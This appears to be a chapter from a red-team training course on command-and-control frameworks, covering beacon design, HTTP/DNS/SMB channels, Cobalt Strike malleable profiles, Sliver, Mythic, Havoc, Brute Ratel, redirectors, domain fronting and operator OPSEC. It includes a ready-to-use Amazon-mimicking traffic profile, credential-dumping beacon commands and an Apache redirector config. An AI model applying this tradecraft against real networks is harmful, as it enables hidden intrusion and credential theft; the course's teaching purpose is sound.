# 19 — C2 Frameworks & Infrastructure

## What Is C2?

Command and Control (C2) is the communication channel between an attacker and compromised systems. The C2 server sends commands to implants (beacons/agents) running on victim machines, receives output, and manages the operation.

```
┌─────────────────────────┐
│     C2 Server            │
│  (attacker's control)    │
│  ├── Team server         │
│  ├── Listener(s)         │
│  └── Operator GUI/CLI    │
└──────────┬──────────────┘
           │  HTTPS / DNS / SMB / ...
     ┌─────┼─────┬─────┐
     ▼     ▼     ▼     ▼
  Beacon  Beacon Beacon Beacon
  (host1) (host2)(host3)(host4)
```

The C2 framework provides:
- Implant generation (compile beacons for target OS/arch)
- Listener management (what protocol/port to receive callbacks on)
- Task management (queue commands, receive results)
- Post-exploitation modules (credential dumping, lateral movement, pivoting)
- Logging and collaboration (multiple operators on one engagement)

## Beacon Architecture

A beacon (also called implant or agent) is the payload running on the victim. Its lifecycle:

```
1. Initial execution (via loader, phishing, exploit)
2. Connect to C2 → register (send hostname, username, OS, PID, etc.)
3. Enter sleep loop:
   ┌──────────────────────────────────────┐
   │  while (true) {                      │
   │      sleep(interval + jitter);       │
   │      check_in_to_c2();              │
   │      if (tasks_available) {          │
   │          task = receive_task();       │
   │          result = execute(task);      │
   │          send_result(result);         │
   │      }                               │
   │  }                                   │
   └──────────────────────────────────────┘
4. Operator sends commands through the C2 GUI
5. Beacon picks up the command on next check-in
6. Executes and returns output
```

### Sleep and Jitter

The beacon doesn't maintain a persistent connection — it checks in periodically:

```
Sleep interval: 60 seconds
Jitter: 25%

Check-in times: 60s, 47s, 72s, 55s, 63s, ...
```

**Jitter** randomizes the sleep interval so the traffic doesn't follow a perfectly regular pattern. Beaconing at exactly 60-second intervals is a telltale sign — jitter makes it look more like normal browsing.

**Interactive mode** (sleep 0): beacon maintains a persistent connection and responds immediately. Useful when you need real-time interaction (running a shell, debugging), but extremely noisy on the network.

### Staged vs Stageless

**Staged:**
```
Loader (tiny, ~4 KB) → connects to C2 → downloads full beacon (~300 KB) → executes
```
- Smaller initial payload (easier to deliver)
- Second stage download is a network indicator
- Stager shellcode is well-signatured

**Stageless:**
```
Full beacon (~300 KB) → connects to C2 → ready
```
- Larger payload (harder to deliver via some channels)
- No second download — one connection establishes the session
- Less network noise

## Communication Channels

### HTTP/HTTPS

The most common channel. Beacon makes HTTP requests that look like normal web traffic:

```
GET /updates/check?id=a3b2c1d0 HTTP/1.1
Host: cdn-assets.legit-looking-domain.com
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) ...
Cookie: session=<encrypted_beacon_data>

HTTP/1.1 200 OK
Content-Type: application/javascript
<encrypted_task_data_disguised_as_js>
```

The C2 data is embedded in HTTP headers, cookies, URI parameters, or the response body — disguised as normal web content.

**HTTPS** adds TLS encryption, preventing network inspection of the payload. The defender sees only the connection metadata (destination IP, SNI hostname, certificate info), not the content.

### DNS

Beacon encodes data in DNS queries. Extremely slow but very hard to block — every network needs DNS.

```
Check-in:
  Query: aGVsbG8.data.c2domain.com → TXT
  Response: TXT "dGFzazogcnVuIHdob2FtaQ=="

Data exfiltration:
  Query: chunk1.b64data.exfil.c2domain.com → A
  Query: chunk2.b64data.exfil.c2domain.com → A
  ...
```

Data is encoded in subdomain labels (max 63 chars each, 253 total). Output is returned in TXT, A, or AAAA records. Throughput is extremely limited (~30 KB/s at best).

**Detection:** High volume of DNS queries to a single domain, unusual subdomain lengths, TXT record queries.

### SMB Named Pipes

For internal pivoting — beacons communicate over SMB named pipes instead of going to the internet:

```
                    Internet
                       │
                  Edge Beacon (HTTP/S to C2)
                       │
                  SMB Named Pipe
              ┌────────┼────────┐
              ▼        ▼        ▼
          Internal   Internal  Internal
          Beacon 1   Beacon 2  Beacon 3
```

Only the edge beacon needs internet access. Internal beacons communicate through the edge beacon via SMB. This reduces the network footprint — only one machine talks to the C2.

### TCP

Direct TCP connection between beacons (peer-to-peer). Similar use case to SMB but uses a raw TCP socket instead of named pipes. Less reliance on Windows SMB infrastructure.

### Other Channels

- **DoH (DNS over HTTPS)** — DNS queries wrapped in HTTPS, harder to inspect
- **WebSockets** — persistent connection disguised as web traffic
- **ICMP** — data in ICMP echo packets (very slow, rarely monitored)
- **Slack/Teams/Discord** — abuse legitimate services as C2 channels. Beacon posts to a channel, C2 reads it and responds. Traffic goes to trusted Microsoft/Slack domains.

## Cobalt Strike

The most widely used commercial C2 framework. Originally a legitimate red team tool, heavily abused by real threat actors.

### Architecture

```
Team Server (Linux)
  ├── Listeners (HTTP, HTTPS, DNS, SMB, TCP)
  ├── Beacon payloads (Windows EXE, DLL, shellcode, PowerShell)
  ├── Post-exploitation modules
  └── Logging and reporting

Cobalt Strike Client (Java GUI)
  ├── Interact with beacons
  ├── Visualize sessions
  ├── Script console (Aggressor Script)
  └── Multiple operators connect to one team server
```

### Malleable C2 Profiles

The defining feature. Profiles customize every aspect of beacon traffic to mimic legitimate applications:

```
# Example: make traffic look like Amazon browsing

http-get {
    set uri "/s/ref=nb_sb_noss_1/167-3294888-0262949/field-keywords=books";
    
    client {
        header "Accept" "*/*";
        header "Host" "www.amazon.com";
        
        metadata {
            base64;
            prepend "session-token=";
            header "Cookie";
        }
    }
    
    server {
        header "Server" "Server";
        header "x-amz-id-1" "THKUYEZKCKPGY5T42PZT";
        header "x-amz-id-2" "a21yZ2xrNDNtdGRsa212bGV3YW85amZuZW9ydG5rZmRuZ2t";
        
        output {
            base64;
            print;
        }
    }
}

http-post {
    set uri "/N4215/adj/amzn.us.sr.iss";
    
    client {
        header "Accept" "*/*";
        header "Content-Type" "text/xml";
        
        id {
            base64;
            prepend "s_";
            header "Cookie";
        }
        
        output {
            base64;
            print;
        }
    }
}
```

The profile controls:
- URIs used for check-in and task retrieval
- HTTP headers and their values
- How data is encoded (base64, XOR, prepend/append strings)
- Where data is placed (cookie, header, body, URI parameter)
- Server response format
- TLS certificate settings
- Process injection settings
- Post-exploitation behavior

### Beacon Object Files (BOFs)

Small compiled C programs that run inside the beacon process — no new process creation, no DLL loading:

```c
// Example BOF: run whoami without spawning a process
#include <windows.h>
#include "beacon.h"

void go(char *args, int alen) {
    DWORD size = 256;
    char username[256];
    GetUserNameA(username, &size);
    BeaconPrintf(CALLBACK_OUTPUT, "User: %s", username);
}
```

BOFs are powerful because:
- Execute in the beacon's memory (no process creation event)
- No DLL loading (no image load event)
- Very small
- Can call Windows APIs directly
- Harder for EDR to detect than fork&run (spawning sacrificial processes)

### Common Beacon Commands

```
shell whoami               — run command in cmd.exe (creates process)
run whoami                 — same as shell
execute-assembly Rubeus.exe — load and run .NET assembly in memory
inject <pid> <shellcode>   — inject shellcode into another process
spawn                      — spawn a new beacon
lateral psexec <target>    — move laterally via PsExec
dcsync <domain> <user>     — DCSync via beacon
hashdump                   — dump local SAM hashes
logonpasswords             — run Mimikatz sekurlsa::logonpasswords
keylogger                  — start keylogging
screenshot                 — capture screen
portscan                   — scan internal network
socks 1080                 — start SOCKS proxy through beacon
```

### Aggressor Script

Cobalt Strike's scripting language for automation:

```
# Automatically run Seatbelt on new beacons
on beacon_initial {
    bexecute_assembly($1, "/path/to/Seatbelt.exe", "all");
}
```

## Sliver

Open-source C2 written in Go. Modern alternative to Cobalt Strike.

```
Advantages over Cobalt Strike:
  - Free and open source
  - Cross-platform implants (Windows, Linux, macOS)
  - Multiplayer support
  - mTLS, WireGuard, HTTP/S, DNS communication
  - Procedural C2 over HTTP (randomized URLs — no static profile to signature)
  - Built-in armory (extension marketplace)
  - Active development
```

Sliver generates unique implants per target — no two beacons have the same binary, making signature-based detection harder.

### Key Features

```
Implant types:
  - Session mode (persistent connection)
  - Beacon mode (periodic check-in like Cobalt Strike)

Pivots:
  - TCP
  - Named pipes
  - WireGuard VPN

Built-in:
  - Execute-assembly (.NET in memory)
  - Sideload (DLL injection)
  - SOCKS5 proxy
  - Port forwarding
  - Armory (community extensions)
```

## Mythic

Open-source C2 with a modular agent architecture. Each agent is a separate project.

```
Architecture:
  Mythic Server (Docker containers)
    ├── Main server (Python)
    ├── Database (PostgreSQL)
    ├── Message broker (RabbitMQ)
    ├── Agents (separate containers):
    │     ├── Apollo (C#, Windows)
    │     ├── Athena (C#, cross-platform)
    │     ├── Merlin (Go, cross-platform)
    │     ├── Poseidon (Go, macOS/Linux)
    │     └── ... community agents
    └── C2 Profiles (separate containers):
          ├── HTTP profile
          ├── WebSocket profile
          └── ... custom profiles
```

Mythic's strength is modularity — agents and C2 profiles are independent. You can write a custom agent in any language and plug it in.

### Web UI

Mythic has a modern web interface (not a Java GUI like Cobalt Strike):
- Real-time callback tracking
- File browser on compromised hosts
- Process listing
- Task history with full I/O
- Credential storage
- MITRE ATT&CK mapping for operations

## Havoc

Open-source C2 written in C/C++ and Go, designed as a modern Cobalt Strike alternative.

```
Features:
  - Demon agent (C, Windows — focused on EDR evasion)
  - Sleep obfuscation (Ekko-style)
  - Indirect syscalls
  - Return address spoofing
  - Module stomping
  - BOF support
  - Token vault (manage stolen tokens)
  - .NET inline execution
  - SOCKS5 proxy
  - Qt5 GUI client
```

Havoc's Demon agent has evasion features built in that would require additional tooling in Cobalt Strike.

## Brute Ratel

Commercial C2 designed specifically for EDR evasion. It is marketed as a legitimate adversary simulation tool.

```
Key features:
  - Badger agent (C, Windows)
  - Syscall-based operation (no ntdll hooks triggered)
  - Stack spoofing
  - Sleep masking with encryption
  - ETW patching
  - AMSI bypass
  - Multiple C2 channels (HTTP/S, DNS, DoH, SMB, TCP)
  - Malleable profiles (called "C4 profiles")
  - LDAP sentinel (automated AD reconnaissance)
```

Brute Ratel (BRc4) gained notoriety when cracked copies were found being used by real threat actors, forcing the developer to implement license verification.

## C2 Infrastructure

### Redirectors

Never expose your C2 server directly. Use redirectors (proxies) between the victim and the C2:

```
Victim → Redirector → C2 Server
              │
         If IR team finds the IP,
         they find the redirector,
         not your C2 server.
         Burn the redirector, spin up a new one.
```

**Types:**
- **Dumb pipe** — simple port forwarding (`socat`, `iptables`, cloud load balancer)
- **Smart redirector** — Apache/Nginx with mod_rewrite rules that forward only C2 traffic and redirect everything else to a legitimate site

```apache
# Apache mod_rewrite as smart redirector
RewriteEngine On

# Only forward requests matching the C2 profile's URI
RewriteCond %{REQUEST_URI} ^/updates/check.*$
RewriteRule ^(.*)$ https://real-c2-server.com$1 [P]

# Everything else goes to a legitimate clone
RewriteRule ^(.*)$ https://www.microsoft.com$1 [P]
```

If an IR team or sandbox browses to the redirector, they see Microsoft's website. Only traffic matching the beacon profile reaches the C2.

### Domain Fronting

Abuse CDN infrastructure to hide C2 traffic behind trusted domains:

```
Beacon sends:
  TLS SNI: cdn.microsoft.com (or any domain on the same CDN)
  Host header: your-c2-domain.azureedge.net

Network inspection sees:
  Connection to cdn.microsoft.com (trusted!)

CDN routes based on Host header:
  → your-c2-domain.azureedge.net → your C2 server
```

The TLS connection is to a trusted domain (Microsoft, Amazon, Google), but the CDN routes the request to your C2 based on the HTTP Host header inside the encrypted TLS tunnel.

**Status:** Most major CDNs (CloudFront, Azure CDN) have mitigated this by requiring the SNI and Host header to match. Some still work with specific configurations or lesser-known CDNs.

### Domain Categorization

Register a domain and get it categorized as a legitimate category (healthcare, technology, finance) so web proxies allow traffic to it:

```
Steps:
  1. Register an expired/aged domain (domains with history are trusted more)
  2. Set up a legitimate-looking website
  3. Submit to categorization services (Bluecoat, McAfee, Palo Alto)
  4. Wait for categorization
  5. Use as C2 domain
```

**Expired domain hijacking:** Buy expired domains that previously hosted legitimate content. They already have categorization, reputation, and backlinks.

### HTTPS Certificates

Use legitimate HTTPS certificates for your C2 domains:

```bash
# Let's Encrypt (free, automated)
certbot certonly --standalone -d c2.yourdomain.com

# Use in Cobalt Strike
# listeners → HTTPS → configure certificate
```

Self-signed certificates are a red flag — legitimate sites use CA-signed certificates.

### DNS C2 Setup

```
1. Register a domain (c2domain.com)
2. Set NS records to point to your C2 server:
   c2domain.com NS → your-c2-server-ip
3. All DNS queries for *.c2domain.com now go to your server
4. Beacon encodes data in subdomain queries
5. C2 responds with data in DNS records
```

### Infrastructure Segregation

Separate your infrastructure by function:

```
Short-haul C2 (HTTPS)
  └── Used for active operations, interactive access
  └── Higher risk of discovery
  └── Expendable — expect to burn these

Long-haul C2 (DNS)
  └── Low-and-slow persistent access
  └── Survives IR remediation of HTTP C2
  └── Hard to detect (DNS is everywhere)

Staging server
  └── Hosts initial payloads
  └── Separate from C2 (if found, doesn't expose C2)

Redirectors (per channel)
  └── HTTP redirector
  └── DNS redirector
  └── Burned and replaced as needed
```

### Operational Security (OPSEC)

```
DO:
  ✓ Use redirectors — never expose C2 directly
  ✓ Use separate domains for staging and C2
  ✓ Use valid HTTPS certificates
  ✓ Categorize domains before use
  ✓ Match malleable profiles to the target environment
  ✓ Use jitter (never exact intervals)
  ✓ Kill beacons when done — don't leave them running
  ✓ Log everything for your report

DON'T:
  ✗ Reuse infrastructure across engagements
  ✗ Use default profiles (they're signatured)
  ✗ Use default ports (4444, 8080)
  ✗ Use self-signed certificates
  ✗ Connect to C2 from your personal IP
  ✗ Use sleep 0 (interactive) for extended periods
  ✗ Run noisy tools (nmap, BloodHound) without discussing with the client
```

---

## Key Takeaways

1. C2 frameworks manage implants via periodic check-ins — sleep + jitter determines the callback pattern
2. Cobalt Strike's malleable C2 profiles customize traffic to mimic legitimate applications — default profiles are signatured
3. BOFs execute in-process without creating new processes or loading DLLs — stealthier than fork&run
4. Sliver and Mythic are capable open-source alternatives with different architectural approaches
5. Redirectors protect C2 servers — only matching traffic is forwarded, everything else hits a decoy
6. Domain fronting hides C2 behind trusted CDN domains (partially mitigated on major CDNs)
7. Infrastructure segregation (short-haul, long-haul, staging) prevents total compromise when one channel is burned

---

[← Previous: 18 — AMSI & ETW Bypasses](18-amsi-etw-bypass.md) | [Next: 20 — Initial Access & Delivery →](20-initial-access.md)
